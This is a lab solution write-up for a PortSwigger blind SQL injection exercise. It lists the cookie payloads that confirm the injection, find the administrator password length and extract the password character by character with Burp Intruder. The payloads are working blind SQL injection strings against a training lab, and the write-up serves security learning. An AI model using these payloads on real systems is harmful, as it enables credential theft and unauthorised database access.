#### Challenge: [LINK](https://portswigger.net/web-security/learning-paths/sql-injection/sql-injection-exploiting-blind-sql-injection-by-triggering-conditional-responses/sql-injection/blind/lab-conditional-responses)

#### Step-by-Step Solution

```mysql
TrackingId=xyz' AND '1'='1
TrackingId=xyz' AND '1'='2
TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a
```

#### Keep changing $1$ from the burp intruder till it hits. The n that hits is the password length
```mysql
TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>$1$)='a
```

#### Now keep changing $1$ from the burp intruder with the simple list payload as [a-z][0-9] 
```mysql
TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='§a§
```

#### Now keep changing this part **2** sequentially and keep changing like the previous step above till you recover the entire password
```mysql
TrackingId=xyz' AND (SELECT SUBSTRING(password,**2**,1) FROM users WHERE username='administrator')='a
```

#### Main Challenge:
```mysql
For more advanced users, the solution described here could be made more elegant in various ways. For example, instead of iterating over every character, you could perform a binary search of the character space. Or you could create a single Intruder attack with two payload positions and the cluster bomb attack type, and work through all permutations of offsets and character values.
```
 

